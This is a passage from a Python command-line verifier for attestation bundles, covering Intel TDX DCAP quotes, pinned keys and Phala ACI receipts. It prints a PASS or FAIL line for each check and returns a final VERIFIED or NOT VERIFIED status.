        att_bundle = _load_bundle_json(opts.attestation) if opts.attestation else None
        fmt = detect_format(bundle)
        checks, appraisal = verify_detailed(
            bundle,
            pin_key=opts.pin_key,
            pin_keyset=opts.pin_keyset,
            require_compose_policy=opts.require_compose_policy,
            allowed_publishers=opts.allow_publisher,
            nonce=opts.nonce,
            hostname=opts.hostname,
            pin_boot_registers=opts.pin_boot_registers,
            pin_tls_spki=opts.pin_tls_spki,
            verify_quote=opts.verify_quote,
            collateral_path=opts.collateral,
            at_epoch=opts.at_epoch,
            dcap_engine=opts.dcap_engine,
            attestation_bundle=att_bundle,
        )
    except Exception as exc:
        if use_json:
            print(json.dumps({"format": None, "verified": False, "checks": {}, "receipt_id": None}))
        else:
            print(f"NOT VERIFIED - {exc}", file=sys.stderr)
        sys.exit(1)
    verified = bool(checks) and all(checks.values())
    if use_json:
        out = {"format": fmt, "verified": verified, "checks": checks,
               "receipt_id": receipt_id_of(fmt, bundle)}
        if appraisal is not None:
            out["appraisal"] = appraisal
        print(json.dumps(out))
    else:
        width = max(len(k) for k in checks)
        for name, ok in checks.items():
            print(f"  {name:<{width}}  {'PASS' if ok else 'FAIL'}")
        if appraisal and appraisal.get("dcap"):
            d = appraisal["dcap"]
            print(f"  tcb_status={d.get('tcb_status')} fmspc={d.get('fmspc')} qe={d.get('qe_status')} module={d.get('tdx_module_id')} engine={d.get('engine')}")
        extra = ""
        if fmt == "phala_aci":
            extra = f" - receipt {receipt_id_of(fmt, bundle)} for model {bundle.get('model')}"
        elif fmt == "phala_aci_attestation":
            host = opts.hostname or bundle.get("hostname")
            extra = f" - Intel TDX attestation{f' for {host}' if host else ''}"
        elif receipt_id_of(fmt, bundle):
            extra = f" - receipt {receipt_id_of(fmt, bundle)}"
        print(f"\n{'VERIFIED' if verified else 'NOT VERIFIED'}{extra}")
    sys.exit(0 if verified else 1)


if __name__ == "__main__":
    main()
